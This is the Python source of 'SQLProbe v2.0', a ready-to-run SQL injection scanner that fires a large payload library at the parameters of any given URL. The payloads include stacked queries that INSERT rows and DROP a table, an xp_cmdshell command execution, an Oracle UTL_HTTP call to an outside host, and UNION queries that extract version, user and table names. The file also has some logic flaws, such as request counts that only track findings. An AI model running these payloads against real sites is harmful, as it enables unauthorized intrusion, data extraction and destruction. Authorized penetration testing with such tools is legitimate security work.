#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║              SQLProbe v2.0 — Professional SQL Injection Scanner              ║
║                     Authorized Security Testing Only                         ║
╚══════════════════════════════════════════════════════════════════════════════╝

  Author   : SQLProbe Security Research
  Version  : 2.0.0
  License  : MIT
  Language : Python 3.8+

  ⚠  LEGAL DISCLAIMER:
     This tool is strictly intended for authorized penetration testing,
     vulnerability assessments, and security research on systems you own
     or have explicit written permission to test.
     Unauthorized use against third-party systems is illegal and unethical.
     The author assumes no liability for misuse of this software.
"""

# ─────────────────────────────────────────────────────────────────────────────
#  STANDARD LIBRARY IMPORTS
# ─────────────────────────────────────────────────────────────────────────────
import argparse
import json
import re
import sys
import time
import threading
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field
from datetime import datetime
from typing import Dict, List, Optional, Tuple
from urllib.parse import parse_qs, urlparse, urlunparse, urlencode

# ─────────────────────────────────────────────────────────────────────────────
#  THIRD-PARTY IMPORTS  (pip install requests colorama)
# ─────────────────────────────────────────────────────────────────────────────
try:
    import requests
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry
except ImportError:
    print("[ERROR] 'requests' library not found. Run: pip install requests")
    sys.exit(1)

try:
    from colorama import Fore, Style, init as colorama_init
    colorama_init(autoreset=True)
    USE_COLOR = True
except ImportError:
    # Graceful fallback if colorama is unavailable
    USE_COLOR = False

    class _Dummy:
        def __getattr__(self, _):
            return ""

    class Fore(_Dummy):   pass
    class Style(_Dummy):  pass


# ─────────────────────────────────────────────────────────────────────────────
#  TERMINAL COLORS HELPER
# ─────────────────────────────────────────────────────────────────────────────
class C:
    """Centralised color shortcuts for consistent terminal output."""
    RED    = Fore.RED    if USE_COLOR else ""
    GREEN  = Fore.GREEN  if USE_COLOR else ""
    YELLOW = Fore.YELLOW if USE_COLOR else ""
    CYAN   = Fore.CYAN   if USE_COLOR else ""
    WHITE  = Fore.WHITE  if USE_COLOR else ""
    BLUE   = Fore.BLUE   if USE_COLOR else ""
    RESET  = Style.RESET_ALL if USE_COLOR else ""
    BRIGHT = Style.BRIGHT    if USE_COLOR else ""


# ─────────────────────────────────────────────────────────────────────────────
#  DATA MODELS
# ─────────────────────────────────────────────────────────────────────────────
@dataclass
class Vulnerability:
    """Represents a single discovered SQL injection vulnerability."""
    url:           str
    parameter:     str
    payload:       str
    method:        str
    vuln_type:     str          # e.g. "Error-Based", "Time-Based Blind", etc.
    severity:      str          # CRITICAL / HIGH / MEDIUM / LOW
    evidence:      str          # snippet of response that triggered detection
    response_time: float = 0.0
    db_hint:       str   = ""   # detected DBMS fingerprint if available


@dataclass
class ScanResult:
    """Aggregated result object returned after a full scan completes."""
    target:          str
    scan_start:      str
    scan_end:        str
    total_requests:  int                     = 0
    vulnerabilities: List[Vulnerability]     = field(default_factory=list)
    tested_params:   List[str]               = field(default_factory=list)
    errors:          List[str]               = field(default_factory=list)


# ─────────────────────────────────────────────────────────────────────────────
#  SQL INJECTION PAYLOAD DATABASE
# ─────────────────────────────────────────────────────────────────────────────
class PayloadLibrary:
    """
    Comprehensive collection of SQL injection payloads grouped by technique.

    Each technique targets a different detection vector:
      - Error-Based   : provokes the DBMS to return a visible error message
      - Boolean-Based : alters response content based on true/false conditions
      - Time-Based    : infers injection via measurable response delays
      - Union-Based   : attempts in-band data extraction via UNION SELECT
      - Stacked       : tests for stacked (multi-statement) query execution
    """

    # ── Error-Based Payloads ──────────────────────────────────────────────────
    ERROR_BASED: List[str] = [
        # Classic single-quote break
        "'",
        "''",
        "`",
        '"',
        # Comment terminators
        "' --",
        "' #",
        "';--",
        # Arithmetic error triggers (MySQL / MSSQL / Oracle)
        "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
        "' AND extractvalue(1,concat(0x7e,(SELECT version())))--",
        "' AND updatexml(1,concat(0x7e,(SELECT version())),1)--",
        "' OR 1=1--",
        "' OR '1'='1",
        "1' ORDER BY 1--",
        "1' ORDER BY 100--",
        # PostgreSQL error
        "' AND 1=CAST((SELECT version()) AS int)--",
        # MSSQL specific
        "'; EXEC xp_cmdshell('dir')--",
        "' AND 1=(SELECT COUNT(*) FROM sysobjects)--",
        # Oracle specific
        "' AND 1=UTL_HTTP.request('http://test')--",
        "' UNION SELECT NULL FROM DUAL--",
        # Double-quote variant
        '" OR "1"="1',
        '" --',
        # Nested quotes
        "1''1",
    ]

    # ── Boolean-Based Blind Payloads ──────────────────────────────────────────
    BOOLEAN_BASED: List[Tuple[str, str]] = [
        # (true_payload, false_payload) — compare page content between both
        ("' AND '1'='1", "' AND '1'='2"),
        ("' AND 1=1--",  "' AND 1=2--"),
        ("1 AND 1=1",    "1 AND 1=2"),
        ("' OR 1=1--",   "' OR 1=2--"),
        ("admin'--",     "invalid_user'--"),
        ("1' AND sleep(0)--", "1' AND sleep(5)--"),
        # Bitwise boolean
        ("1 AND 1&1=1",  "1 AND 1&1=0"),
    ]

    # ── Time-Based Blind Payloads ─────────────────────────────────────────────
    TIME_BASED: List[str] = [
        # MySQL / MariaDB
        "' AND SLEEP(5)--",
        "1; SELECT SLEEP(5)--",
        "' OR SLEEP(5)--",
        "'; WAITFOR DELAY '0:0:5'--",          # MSSQL
        "1; WAITFOR DELAY '0:0:5'--",          # MSSQL
        "' AND 1=(SELECT 1 FROM PG_SLEEP(5))--",  # PostgreSQL
        "'; SELECT pg_sleep(5)--",             # PostgreSQL
        "' OR pg_sleep(5)--",                  # PostgreSQL
        # Oracle (uses DBMS_PIPE)
        "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--",
        # Benchmark-based (MySQL) — CPU-time side channel
        "' AND BENCHMARK(5000000,MD5(1))--",
        "1 AND BENCHMARK(5000000,SHA1(1))--",
    ]

    # ── Union-Based Payloads (column-count probing 1–10) ─────────────────────
    UNION_BASED: List[str] = [
        f"' UNION SELECT {','.join(['NULL'] * i)}--" for i in range(1, 11)
    ] + [
        f"' UNION ALL SELECT {','.join(['NULL'] * i)}--" for i in range(1, 11)
    ] + [
        # Version/database extraction attempts
        "' UNION SELECT NULL,version(),NULL--",
        "' UNION SELECT NULL,database(),NULL--",
        "' UNION SELECT NULL,user(),NULL--",
        "' UNION SELECT 1,@@version,3--",
        "' UNION SELECT 1,table_name,3 FROM information_schema.tables--",
    ]

    # ── Stacked Queries ───────────────────────────────────────────────────────
    STACKED: List[str] = [
        "'; SELECT 1--",
        "'; SELECT SLEEP(0)--",
        "1; SELECT 1=1--",
        "'; INSERT INTO test VALUES(1)--",
        "'; DROP TABLE IF EXISTS sqlprobe_test--",
    ]

    # ── DBMS-Specific Error Signatures ───────────────────────────────────────
    # Used to detect which database engine is running and confirm injection.
    DB_ERROR_PATTERNS: Dict[str, List[str]] = {
        "MySQL": [
            r"you have an error in your sql syntax",
            r"warning: mysql",
            r"mysql_fetch",
            r"mysql_num_rows",
            r"supplied argument is not a valid mysql",
            r"unclosed quotation mark",
            r"mysql server version for the right syntax",
        ],
        "PostgreSQL": [
            r"pg_query\(\)",
            r"pg_exec\(\)",
            r"postgresql.*error",
            r"warning.*pg_",
            r"valid postgresql result",
            r"npgsql\.",
            r"syntax error at or near",
        ],
        "MSSQL": [
            r"microsoft.*ole db provider for sql server",
            r"odbc.*sql server",
            r"sqlexception",
            r"\[sqlserver\]",
            r"unclosed quotation mark after the character string",
            r"incorrect syntax near",
            r"mssql_",
        ],
        "Oracle": [
            r"ora-\d{5}",
            r"oracle.*driver",
            r"warning.*oci_",
            r"quoted string not properly terminated",
            r"sql command not properly ended",
        ],
        "SQLite": [
            r"sqlite3::",
            r"sqlite_",
            r"warning.*sqlite",
            r"unrecognized token",
        ],
        "Generic": [
            r"sql syntax",
            r"sql error",
            r"database error",
            r"query failed",
            r"syntax error",
            r"invalid query",
            r"unexpected end of sql",
            r"division by zero",
            r"unterminated string",
        ],
    }


# ─────────────────────────────────────────────────────────────────────────────
#  HTTP CLIENT WRAPPER
# ─────────────────────────────────────────────────────────────────────────────
class HTTPClient:
    """
    Thread-safe HTTP client with automatic retry logic, configurable timeouts,
    custom headers, proxy support, and optional cookie injection.
    """

    # Realistic browser user-agents to avoid trivial bot detection
    _USER_AGENTS: List[str] = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 "
        "(KHTML, like Gecko) Version/17.4 Safari/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    ]

    def __init__(
        self,
        timeout:    int  = 15,
        proxy:      Optional[str] = None,
        cookies:    Optional[str] = None,
        headers:    Optional[Dict[str, str]] = None,
        verify_ssl: bool = True,
        delay:      float = 0.0,
    ) -> None:
        self.timeout    = timeout
        self.delay      = delay
        self._lock      = threading.Lock()

        # Build a persistent session with automatic retry on transient errors
        self.session = requests.Session()
        retry_policy = Retry(
            total=3,
            backoff_factor=0.5,
            status_forcelist=[500, 502, 503, 504],
            allowed_methods=["GET", "POST"],
        )
        adapter = HTTPAdapter(max_retries=retry_policy)
        self.session.mount("http://",  adapter)
        self.session.mount("https://", adapter)

        # Default headers — rotate user-agent per request for stealth
        self.session.headers.update({
            "User-Agent":      self._USER_AGENTS[0],
            "Accept":          "text/html,application/xhtml+xml,*/*;q=0.9",
            "Accept-Language": "en-US,en;q=0.9",
            "Accept-Encoding": "gzip, deflate",
            "Connection":      "keep-alive",
        })

        # Merge caller-supplied headers
        if headers:
            self.session.headers.update(headers)

        # Parse and attach cookies
        if cookies:
            for pair in cookies.split(";"):
                if "=" in pair:
                    k, v = pair.strip().split("=", 1)
                    self.session.cookies.set(k.strip(), v.strip())

        # Proxy configuration
        if proxy:
            self.session.proxies = {"http": proxy, "https": proxy}

        self.session.verify = verify_ssl

    # ─────────────────────────────────────────────────────────────────────────
    def get(self, url: str, **kwargs) -> Optional[requests.Response]:
        """Send a GET request; returns None on network failure."""
        if self.delay:
            time.sleep(self.delay)
        try:
            return self.session.get(url, timeout=self.timeout, **kwargs)
        except requests.RequestException:
            return None

    # ─────────────────────────────────────────────────────────────────────────
    def post(self, url: str, data: Dict, **kwargs) -> Optional[requests.Response]:
        """Send a POST request; returns None on network failure."""
        if self.delay:
            time.sleep(self.delay)
        try:
            return self.session.post(url, data=data, timeout=self.timeout, **kwargs)
        except requests.RequestException:
            return None


# ─────────────────────────────────────────────────────────────────────────────
#  CORE SCANNER ENGINE
# ─────────────────────────────────────────────────────────────────────────────
class SQLInjectionScanner:
    """
    Main scanning engine that orchestrates all injection techniques against
    a target URL.

    Detection Pipeline:
      1. Baseline request  — capture the normal response fingerprint
      2. Error-Based tests — inject error-triggering payloads, check for DBMS messages
      3. Boolean-Based     — compare true/false response deltas
      4. Time-Based Blind  — measure response-time anomalies (≥ threshold)
      5. Union-Based       — probe for in-band data exfiltration vectors
      6. Report generation — JSON + terminal summary
    """

    # Minimum response-time delta (seconds) to classify as time-based injection
    TIME_THRESHOLD = 4.5

    def __init__(self, client: HTTPClient, config: argparse.Namespace) -> None:
        self.client   = client
        self.config   = config
        self.payloads = PayloadLibrary()
        self._lock    = threading.Lock()

    # ─────────────────────────────────────────────────────────────────────────
    #  URL PARAMETER UTILITIES
    # ─────────────────────────────────────────────────────────────────────────
    @staticmethod
    def extract_params(url: str) -> Dict[str, List[str]]:
        """Parse all query-string parameters from the given URL."""
        parsed = urlparse(url)
        return parse_qs(parsed.query, keep_blank_values=True)

    @staticmethod
    def inject_param(url: str, param: str, payload: str) -> str:
        """
        Return a modified URL where `param` is replaced with `payload`.
        All other parameters remain unchanged.
        """
        parsed     = urlparse(url)
        params     = parse_qs(parsed.query, keep_blank_values=True)
        params[param] = [payload]
        new_query  = urlencode(params, doseq=True)
        return urlunparse(parsed._replace(query=new_query))

    # ─────────────────────────────────────────────────────────────────────────
    #  BASELINE FINGERPRINTING
    # ─────────────────────────────────────────────────────────────────────────
    def _baseline(self, url: str, method: str, data: Optional[Dict] = None) -> Optional[requests.Response]:
        """
        Fetch an unmodified response to establish a reference fingerprint.
        This allows boolean-based comparison to detect content changes.
        """
        if method == "POST":
            return self.client.post(url, data or {})
        return self.client.get(url)

    # ─────────────────────────────────────────────────────────────────────────
    #  DATABASE ERROR PATTERN MATCHING
    # ─────────────────────────────────────────────────────────────────────────
    def _match_db_error(self, body: str) -> Tuple[bool, str, str]:
        """
        Scan the response body for known DBMS error signatures.

        Returns:
            (matched: bool, db_type: str, evidence: str)
        """
        lower_body = body.lower()
        for db_type, patterns in self.payloads.DB_ERROR_PATTERNS.items():
            for pattern in patterns:
                match = re.search(pattern, lower_body)
                if match:
                    # Extract a short surrounding context for the report
                    start   = max(0, match.start() - 40)
                    end     = min(len(body), match.end() + 80)
                    snippet = body[start:end].strip()
                    return True, db_type, snippet
        return False, "", ""

    # ─────────────────────────────────────────────────────────────────────────
    #  TECHNIQUE 1: ERROR-BASED DETECTION
    # ─────────────────────────────────────────────────────────────────────────
    def _test_error_based(
        self,
        url:    str,
        param:  str,
        method: str,
        base_data: Dict,
    ) -> Optional[Vulnerability]:
        """
        Inject error-based payloads into `param` and check whether the
        response body contains a recognisable DBMS error string.

        This is the highest-confidence detection method — a visible error
        message is definitive proof of unsanitised input reaching the query.
        """
        for payload in self.payloads.ERROR_BASED:
            injected_url  = self.inject_param(url, param, payload)
            injected_data = {**base_data, param: payload} if method == "POST" else base_data

            if method == "POST":
                resp = self.client.post(url, data=injected_data)
            else:
                resp = self.client.get(injected_url)

            if resp is None:
                continue

            matched, db_type, evidence = self._match_db_error(resp.text)
            if matched:
                return Vulnerability(
                    url        = injected_url if method == "GET" else url,
                    parameter  = param,
                    payload    = payload,
                    method     = method,
                    vuln_type  = "Error-Based",
                    severity   = "CRITICAL",
                    evidence   = evidence[:200],
                    db_hint    = db_type,
                )

        return None

    # ─────────────────────────────────────────────────────────────────────────
    #  TECHNIQUE 2: BOOLEAN-BASED BLIND DETECTION
    # ─────────────────────────────────────────────────────────────────────────
    def _test_boolean_based(
        self,
        url:       str,
        param:     str,
        method:    str,
        base_data: Dict,
        baseline_len: int,
    ) -> Optional[Vulnerability]:
        """
        Send TRUE and FALSE condition payloads and compare response body
        lengths. A significant difference indicates the application's output
        is conditionally altered by injected logic — a clear blind SQLi signal.

        Threshold: responses must differ by at least 20 characters to reduce
        false positives caused by dynamic content (ads, timestamps, etc.).
        """
        DIFF_THRESHOLD = 20  # characters

        for true_payload, false_payload in self.payloads.BOOLEAN_BASED:
            # ── True condition request ────────────────────────────────────────
            if method == "POST":
                resp_true = self.client.post(url, data={**base_data, param: true_payload})
            else:
                resp_true = self.client.get(self.inject_param(url, param, true_payload))

            # ── False condition request ───────────────────────────────────────
            if method == "POST":
                resp_false = self.client.post(url, data={**base_data, param: false_payload})
            else:
                resp_false = self.client.get(self.inject_param(url, param, false_payload))

            if resp_true is None or resp_false is None:
                continue

            len_true  = len(resp_true.text)
            len_false = len(resp_false.text)
            delta     = abs(len_true - len_false)

            if delta >= DIFF_THRESHOLD:
                evidence = (
                    f"TRUE payload length={len_true} | "
                    f"FALSE payload length={len_false} | "
                    f"delta={delta}"
                )
                return Vulnerability(
                    url       = url,
                    parameter = param,
                    payload   = f"TRUE: {true_payload}  |  FALSE: {false_payload}",
                    method    = method,
                    vuln_type = "Boolean-Based Blind",
                    severity  = "HIGH",
                    evidence  = evidence,
                )

        return None

    # ─────────────────────────────────────────────────────────────────────────
    #  TECHNIQUE 3: TIME-BASED BLIND DETECTION
    # ─────────────────────────────────────────────────────────────────────────
    def _test_time_based(
        self,
        url:    str,
        param:  str,
        method: str,
        base_data: Dict,
    ) -> Optional[Vulnerability]:
        """
        Inject time-delay payloads (SLEEP, WAITFOR, pg_sleep …) and measure
        actual response time. If the server response exceeds TIME_THRESHOLD
        seconds, injection is confirmed.

        Each payload is tested twice to account for transient network latency,
        reducing false positives on slow connections.
        """
        for payload in self.payloads.TIME_BASED:
            delays = []
            for _ in range(2):  # Double-check to improve confidence
                t0 = time.monotonic()
                if method == "POST":
                    resp = self.client.post(url, data={**base_data, param: payload})
                else:
                    resp = self.client.get(self.inject_param(url, param, payload))
                elapsed = time.monotonic() - t0

                if resp is None:
                    break
                delays.append(elapsed)

            if len(delays) == 2 and min(delays) >= self.TIME_THRESHOLD:
                evidence = f"Response times: {delays[0]:.2f}s, {delays[1]:.2f}s (threshold={self.TIME_THRESHOLD}s)"
                return Vulnerability(
                    url           = url,
                    parameter     = param,
                    payload       = payload,
                    method        = method,
                    vuln_type     = "Time-Based Blind",
                    severity      = "HIGH",
                    evidence      = evidence,
                    response_time = min(delays),
                )

        return None

    # ─────────────────────────────────────────────────────────────────────────
    #  TECHNIQUE 4: UNION-BASED DETECTION
    # ─────────────────────────────────────────────────────────────────────────
    def _test_union_based(
        self,
        url:    str,
        param:  str,
        method: str,
        base_data: Dict,
    ) -> Optional[Vulnerability]:
        """
        Attempt UNION SELECT payloads with varying column counts.
        Detection relies on:
          a) Absence of DBMS errors (column count matched the original query)
          b) Presence of injected NULL markers or version strings in the response

        This technique enables direct in-band data extraction when successful.
        """
        for payload in self.payloads.UNION_BASED:
            if method == "POST":
                resp = self.client.post(url, data={**base_data, param: payload})
            else:
                resp = self.client.get(self.inject_param(url, param, payload))

            if resp is None:
                continue

            body = resp.text.lower()

            # Positive signals: no column-count error AND version/table data visible
            version_visible = any(
                kw in body for kw in ["mysql", "mariadb", "postgresql", "microsoft", "sqlite", "8.0", "5.7", "14."]
            )
            no_column_error = "used" not in body or "columns" not in body

            if version_visible and no_column_error:
                # Extract a snippet for the evidence field
                idx = next(
                    (body.find(kw) for kw in ["mysql", "mariadb", "postgresql"] if kw in body),
                    0,
                )
                evidence = resp.text[max(0, idx - 20):idx + 100].strip()
                return Vulnerability(
                    url       = url,
                    parameter = param,
                    payload   = payload,
                    method    = method,
                    vuln_type = "Union-Based",
                    severity  = "CRITICAL",
                    evidence  = evidence[:200],
                )

        return None

    # ─────────────────────────────────────────────────────────────────────────
    #  PARAMETER SCANNER  (runs all techniques for one parameter)
    # ─────────────────────────────────────────────────────────────────────────
    def _scan_parameter(
        self,
        url:      str,
        param:    str,
        method:   str,
        base_data: Dict,
        baseline_len: int,
        result:   ScanResult,
    ) -> None:
        """
        Run the full detection pipeline for a single URL parameter.
        Results are appended to `result.vulnerabilities` in a thread-safe manner.
        """
        techniques = [
            ("Error-Based",    lambda: self._test_error_based(url, param, method, base_data)),
            ("Boolean-Based",  lambda: self._test_boolean_based(url, param, method, base_data, baseline_len)),
            ("Time-Based",     lambda: self._test_time_based(url, param, method, base_data)),
            ("Union-Based",    lambda: self._test_union_based(url, param, method, base_data)),
        ]

        # Skip certain expensive techniques if the user chose fast-mode
        if getattr(self.config, "fast", False):
            techniques = techniques[:2]

        for tech_name, test_fn in techniques:
            vuln = test_fn()
            if vuln:
                with self._lock:
                    result.vulnerabilities.append(vuln)
                    result.total_requests += 1
                # Once one vulnerability is confirmed for this param, stop
                # further testing to avoid redundant traffic
                if self.config.stop_on_first:
                    break

    # ─────────────────────────────────────────────────────────────────────────
    #  PUBLIC SCAN ENTRY POINT
    # ─────────────────────────────────────────────────────────────────────────
    def scan(
        self,
        url:    str,
        method: str = "GET",
        data:   Optional[Dict] = None,
    ) -> ScanResult:
        """
        Execute a full SQL injection scan against `url`.

        Args:
            url    : Target URL (with or without query parameters)
            method : HTTP method to use — "GET" or "POST"
            data   : POST body parameters (only used when method="POST")

        Returns:
            ScanResult containing all discovered vulnerabilities.
        """
        start_ts = datetime.now().isoformat(timespec="seconds")
        result   = ScanResult(target=url, scan_start=start_ts, scan_end="")

        # ── Resolve parameters to test ────────────────────────────────────────
        if method == "GET":
            params    = self.extract_params(url)
            base_data = {}
        else:
            params    = {k: [v] for k, v in (data or {}).items()}
            base_data = data or {}

        if not params:
            Logger.warn("No parameters detected in the target URL / POST data.")
            result.scan_end = datetime.now().isoformat(timespec="seconds")
            return result

        Logger.info(f"Detected {len(params)} parameter(s): {', '.join(params.keys())}")

        # ── Baseline request ──────────────────────────────────────────────────
        baseline_resp = self._baseline(url, method, base_data)
        baseline_len  = len(baseline_resp.text) if baseline_resp else 0

        result.tested_params = list(params.keys())

        # ── Concurrent parameter scanning ─────────────────────────────────────
        threads = min(getattr(self.config, "threads", 5), len(params))
        with ThreadPoolExecutor(max_workers=threads) as pool:
            futures = {
                pool.submit(
                    self._scan_parameter,
                    url, param, method, base_data, baseline_len, result
                ): param
                for param in params
            }
            for future in as_completed(futures):
                param = futures[future]
                try:
                    future.result()
                    Logger.ok(f"Finished testing parameter: [{param}]")
                except Exception as exc:
                    Logger.error(f"Error while testing [{param}]: {exc}")
                    result.errors.append(str(exc))

        result.scan_end = datetime.now().isoformat(timespec="seconds")
        return result


# ─────────────────────────────────────────────────────────────────────────────
#  TERMINAL LOGGER
# ─────────────────────────────────────────────────────────────────────────────
class Logger:
    """Standardised, colour-coded terminal output with timestamps."""

    @staticmethod
    def _ts() -> str:
        return datetime.now().strftime("%H:%M:%S")

    @staticmethod
    def info(msg: str)  -> None: print(f"{C.CYAN}[{Logger._ts()}] [INFO]{C.RESET}  {msg}")
    @staticmethod
    def ok(msg: str)    -> None: print(f"{C.GREEN}[{Logger._ts()}] [OK]  {C.RESET}  {msg}")
    @staticmethod
    def warn(msg: str)  -> None: print(f"{C.YELLOW}[{Logger._ts()}] [WARN]{C.RESET}  {msg}")
    @staticmethod
    def error(msg: str) -> None: print(f"{C.RED}[{Logger._ts()}] [ERR] {C.RESET}  {msg}")
    @staticmethod
    def vuln(msg: str)  -> None: print(f"{C.RED}{C.BRIGHT}[{Logger._ts()}] [VULN]{C.RESET}  {msg}")
    @staticmethod
    def sep()           -> None: print(f"{C.BLUE}{'─' * 72}{C.RESET}")


# ─────────────────────────────────────────────────────────────────────────────
#  REPORT GENERATOR
# ─────────────────────────────────────────────────────────────────────────────
class ReportGenerator:
    """
    Converts a ScanResult into human-readable terminal output and/or a
    structured JSON file suitable for inclusion in security reports or
    CI/CD pipeline gates.
    """

    SEVERITY_ORDER = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3}

    @classmethod
    def print_summary(cls, result: ScanResult) -> None:
        """Render a formatted summary table to stdout."""
        Logger.sep()
        print(f"\n{C.BRIGHT}{'═' * 72}")
        print(f"  SQLProbe Scan Report  —  {result.scan_end}")
        print(f"{'═' * 72}{C.RESET}")
        print(f"  Target      : {result.target}")
        print(f"  Parameters  : {', '.join(result.tested_params) or 'None'}")
        print(f"  Started     : {result.scan_start}")
        print(f"  Completed   : {result.scan_end}")
        print(f"  Requests    : {result.total_requests}")
        print()

        vulns = sorted(result.vulnerabilities, key=lambda v: cls.SEVERITY_ORDER.get(v.severity, 9))

        if not vulns:
            print(f"  {C.GREEN}✔  No SQL injection vulnerabilities detected.{C.RESET}")
        else:
            print(f"  {C.RED}{C.BRIGHT}⚠  {len(vulns)} VULNERABILITY(IES) FOUND{C.RESET}")
            print()
            for idx, v in enumerate(vulns, 1):
                sev_color = C.RED if v.severity == "CRITICAL" else C.YELLOW
                print(f"  [{idx}] {sev_color}{v.severity}{C.RESET}  —  {v.vuln_type}")
                print(f"       Parameter : {v.parameter}")
                print(f"       Method    : {v.method}")
                print(f"       Payload   : {v.payload[:80]}")
                print(f"       DB Hint   : {v.db_hint or 'Unknown'}")
                print(f"       Evidence  : {v.evidence[:120]}")
                if v.response_time:
                    print(f"       Resp Time : {v.response_time:.2f}s")
                print()

        print(f"{'═' * 72}{C.RESET}\n")

    @classmethod
    def save_json(cls, result: ScanResult, path: str) -> None:
        """Serialise the full ScanResult to a JSON file."""
        payload = {
            "tool"       : "SQLProbe v2.0",
            "target"     : result.target,
            "scan_start" : result.scan_start,
            "scan_end"   : result.scan_end,
            "total_requests": result.total_requests,
            "tested_parameters": result.tested_params,
            "vulnerabilities": [
                {
                    "severity"     : v.severity,
                    "type"         : v.vuln_type,
                    "parameter"    : v.parameter,
                    "method"       : v.method,
                    "payload"      : v.payload,
                    "db_hint"      : v.db_hint,
                    "evidence"     : v.evidence,
                    "response_time": v.response_time,
                    "url"          : v.url,
                }
                for v in result.vulnerabilities
            ],
            "errors": result.errors,
        }
        with open(path, "w", encoding="utf-8") as fh:
            json.dump(payload, fh, indent=2, ensure_ascii=False)
        Logger.ok(f"JSON report saved → {path}")


# ─────────────────────────────────────────────────────────────────────────────
#  BANNER
# ─────────────────────────────────────────────────────────────────────────────
BANNER = r"""
  ____  ___  _     ____            _
 / ___||/ _ \| |   |  _ \ _ __ ___| |__   ___
 \___ \| | | | |   | |_) | '__/ _ \ '_ \ / _ \
  ___) | |_| | |___|  __/| | |  __/ |_) |  __/
 |____/ \__\_\_____|_|   |_|  \___|_.__/ \___|

  Professional SQL Injection Vulnerability Scanner
  Version 2.0.0  |  For Authorized Testing Only
"""


# ─────────────────────────────────────────────────────────────────────────────
#  ARGUMENT PARSER
# ─────────────────────────────────────────────────────────────────────────────
def build_parser() -> argparse.ArgumentParser:
    """
    Define the command-line interface.

    Usage examples:
        # Basic GET scan
        python sqlprobe.py -u "http://testphp.vulnweb.com/listproducts.php?cat=1"

        # POST form scan with cookie auth
        python sqlprobe.py -u "http://target.local/login" -m POST -d "user=admin&pass=test" --cookies "session=abc123"

        # Fast mode (error + boolean only), 10 threads, save JSON report
        python sqlprobe.py -u "http://target.local/page?id=1" --fast -t 10 -o report.json

        # Use Burp Suite proxy for traffic inspection
        python sqlprobe.py -u "http://target.local/page?id=1" -p http://127.0.0.1:8080
    """
    p = argparse.ArgumentParser(
        prog="sqlprobe",
        description="SQLProbe — Professional SQL Injection Vulnerability Scanner",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )

    # ── Required ──────────────────────────────────────────────────────────────
    p.add_argument(
        "-u", "--url",
        required=True,
        metavar="URL",
        help="Target URL to scan (include query parameters for GET scans)",
    )

    # ── HTTP options ──────────────────────────────────────────────────────────
    p.add_argument("-m", "--method",  default="GET", choices=["GET", "POST"], help="HTTP method (default: GET)")
    p.add_argument("-d", "--data",    default="",    metavar="DATA",          help='POST body: "param1=val1&param2=val2"')
    p.add_argument("--cookies",       default="",    metavar="COOKIES",       help='Cookie header: "name=val; name2=val2"')
    p.add_argument("--headers",       default="",    metavar="HEADERS",       help='Extra headers JSON: \'{"X-Token":"abc"}\'')
    p.add_argument("-p", "--proxy",   default=None,  metavar="PROXY",         help="HTTP proxy URL (e.g. http://127.0.0.1:8080)")
    p.add_argument("--timeout",       default=15,    type=int,                help="Request timeout in seconds (default: 15)")
    p.add_argument("--no-ssl-verify", action="store_true",                    help="Disable SSL certificate verification")
    p.add_argument("--delay",         default=0.0,   type=float, metavar="SEC", help="Delay between requests in seconds (rate limiting)")

    # ── Scan behaviour ────────────────────────────────────────────────────────
    p.add_argument("-t", "--threads",       default=5,  type=int,  help="Number of parallel threads (default: 5)")
    p.add_argument("--fast",                action="store_true",   help="Fast mode: error-based and boolean-based only")
    p.add_argument("--stop-on-first",       action="store_true",   help="Stop testing a parameter after the first vuln found")
    p.add_argument("--time-threshold",      default=4.5, type=float, help="Min delay (s) to flag as time-based injection (default: 4.5)")

    # ── Output ────────────────────────────────────────────────────────────────
    p.add_argument("-o", "--output", default="", metavar="FILE", help="Save results to a JSON file")
    p.add_argument("-q", "--quiet",  action="store_true",        help="Suppress banner and info messages")

    return p


# ─────────────────────────────────────────────────────────────────────────────
#  MAIN ENTRY POINT
# ─────────────────────────────────────────────────────────────────────────────
def main() -> None:
    parser = build_parser()
    args   = parser.parse_args()

    # ── Banner ────────────────────────────────────────────────────────────────
    if not args.quiet:
        print(f"{C.CYAN}{C.BRIGHT}{BANNER}{C.RESET}")

    # ── Parse optional extra headers ─────────────────────────────────────────
    extra_headers: Dict[str, str] = {}
    if args.headers:
        try:
            extra_headers = json.loads(args.headers)
        except json.JSONDecodeError:
            Logger.error("--headers must be valid JSON, e.g. '{\"X-Auth\": \"token\"}'")
            sys.exit(1)

    # ── Parse POST data ───────────────────────────────────────────────────────
    post_data: Dict[str, str] = {}
    if args.data:
        for pair in args.data.split("&"):
            if "=" in pair:
                k, v = pair.split("=", 1)
                post_data[k] = v

    # ── Validate URL ──────────────────────────────────────────────────────────
    parsed = urlparse(args.url)
    if parsed.scheme not in ("http", "https"):
        Logger.error("URL must begin with http:// or https://")
        sys.exit(1)

    # ── Build HTTP client ─────────────────────────────────────────────────────
    client = HTTPClient(
        timeout    = args.timeout,
        proxy      = args.proxy,
        cookies    = args.cookies or None,
        headers    = extra_headers or None,
        verify_ssl = not args.no_ssl_verify,
        delay      = args.delay,
    )

    # ── Build scanner ─────────────────────────────────────────────────────────
    args.stop_on_first = args.stop_on_first  # alias for clarity inside scanner
    SQLInjectionScanner.TIME_THRESHOLD = args.time_threshold

    scanner = SQLInjectionScanner(client=client, config=args)

    # ── Run scan ──────────────────────────────────────────────────────────────
    Logger.info(f"Starting scan  →  {args.url}")
    Logger.info(f"Method: {args.method}  |  Threads: {args.threads}  |  Fast: {args.fast}")
    Logger.sep()

    result = scanner.scan(
        url    = args.url,
        method = args.method,
        data   = post_data if args.method == "POST" else None,
    )

    # ── Print report ──────────────────────────────────────────────────────────
    ReportGenerator.print_summary(result)

    # ── Save JSON ─────────────────────────────────────────────────────────────
    if args.output:
        ReportGenerator.save_json(result, args.output)

    # Exit code 1 if vulnerabilities were found (useful for CI pipelines)
    sys.exit(1 if result.vulnerabilities else 0)


# ─────────────────────────────────────────────────────────────────────────────
if __name__ == "__main__":
    main()
